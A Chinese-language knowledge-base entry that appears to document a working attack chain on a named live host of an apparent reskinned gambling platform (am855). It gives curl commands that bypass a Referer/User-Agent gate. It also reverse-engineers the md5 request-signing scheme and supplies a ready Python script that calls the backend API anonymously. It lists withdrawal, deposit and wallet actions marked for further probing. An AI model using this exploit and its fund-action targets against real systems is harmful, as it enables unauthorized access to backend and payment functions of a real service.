# am855 换皮盘 :6524：402 网关绕过 + md5 签名复算 → 匿名打通 /tools/_ajax（实证）

## 定位
本条是两条既有条目的**串联实证**，不重复其细节：
- `kb:id614`：:6524 的 openresty 402 只是 Referer+UA 门，补头即 402→200。
- `kb:id612`：`/tools/_ajax/<Action>` 签名 `md5(host+path+wi(key))` 可离线复算。
- **本条新增价值**：把 402 穿透与签名打通成一条链，给出「真打通后端」的判据（返回 code=success 且回显 siteId/配置），并明确 guestRegister 等 Action 的失败属**参数维度未对齐**而非通路阻断。

## 前置条件
- 目标为 am855 系换皮盘（注册页 `/register?key=<数字>`，前端 Vite 构建；落地口如 `gtnsfxnv-hf332com.xyz:6524`）。
- 出网可达（本机直连即可，无需代理）；无需任何账号/凭证。

## 步骤 1：确认 402 是门（阴性对照）
```
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sk -A "$UA" -D - https://gtnsfxnv-hf332com.xyz:6524/register?key=567666
```
未带 Referer → `HTTP/2 402`、`content-length: 164`、body `<title>402 Payment Required</title>...openresty`。
**判据：openresty 生成的 ~164B 固定页 = 有门前置，不是停服。**

## 步骤 2：补 Referer+UA，402→200
```
curl -sk -H "Referer: https://gtnsfxnv-hf332com.xyz:6524/" -A "$UA" \
  https://gtnsfxnv-hf332com.xyz:6524/register?key=567666
```
预期 `200`、~6131B，Vue3+Vite SPA，含 `/assets/index-dt_29t1g.js`。
要点：**Referer 必须精确为 `scheme://host:port/`**；UA 必须为浏览器 UA。任缺一 → 402。

## 步骤 3：逆向签名算法
从 `services-*.js`（入口 index.js 的 modulepreload 里取 chunk 名）拿到：
```
function _i(e,t,a){return md5(e + t + wi(a))}      // e=host, t=path
function wi(e){return e.replace(/2/g,'B').replace(/7/g,'G')}   // 2→B, 7→G
encryKey   = Date.now() + 随机数
encryValue = md5( hostname + "/tools/_ajax/" + Action + wi(encryKey) )
```
MD5 实体在 `vendor-*.js`（常量 `1732584193`，导出别名 `Q1 as m`）。

## 步骤 4：匿名调用后端（真打通判据）
```python
import hashlib, time, random, json, requests
HOST="gtnsfxnv-hf332com.xyz"; PORT=6524
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"
def wi(s): return s.replace("2","B").replace("7","G")
def call(action, req=None):
    key = str(int(time.time()*1000)) + str(random.randint(1000,9999))
    val = hashlib.md5((HOST + "/tools/_ajax/" + action + wi(key)).encode()).hexdigest()
    body = {"Action": action, "Requirement": req or [], "encryKey": key, "encryValue": val}
    return requests.post(f"https://{HOST}:{PORT}/tools/_ajax/{action}",
        headers={"Referer": f"https://{HOST}:{PORT}/", "User-Agent": UA,
                 "Content-Type": "application/json"},
        data=json.dumps(body), verify=False, timeout=15)
print(call("getSiteInitData").text)
```
**成功判据**：返回 `{"code":"success","data":{"backData":{"config":{"name":"鸿发国际","siteId":40054,"sitePath":"F179","apiPrefix":"f4z","digitalWalletStatus":1,"walletTransferStatus":1,...}}}}`。
即：无需账号，签名可离线复算并被后端接受、回显真实站点配置 ⇒ 网关鉴权绕过 + 签名算法完全泄露成立。

## 资金面 Action 契约（从 bundle grep 得到，供后续验证）
```
grep -oE 'Action:"[^"]+"' services-*.js | sort -u   # 122+ 个
```
含：`withDraw/apply`、`withDraw/immediateAudit`、`getUserBanlanceWithdraw`、`member/getBindUrl`、`member/setDigitalWallet`、`walletTransfer/deposit`、`yuebaoToAliApply` 等。

## 失败常见原因
- **一直 402**：Referer 域名/端口不对，或 UA 是 curl 默认 → 严格对齐 `scheme://host:port/` + 浏览器 UA。
- **签名 400/校验失败**：path 必须带前缀 `/tools/_ajax/` + 精确 Action 大小写；wi 替换只对 encryKey 做（2→B,7→G）。
- **个别 Action 报「错误站点」**（如 guestRegister/getBindUrl）：属**参数维度未对齐**（缺 siteId/path 等业务参数），不是通路被阻断——继续补参数反而可能打通。
- **资金写面（withdraw/提现）不落地**：`/tools/_ajax` 只做签名，资金写面通常还挂会话/会员态校验，需先建号拿会话（见 kb:id612 后续链）。

## 与既有条目的关系
与 `kb:id614`（402 门绕过）同目标同手法，本条为其**下游实证增量**（签名真打通后端 + 真打通判据 + 参数维度失败辨析）；若需 402 绕过与 bundle 下载的完整逐条请求，直接看 kb:id614。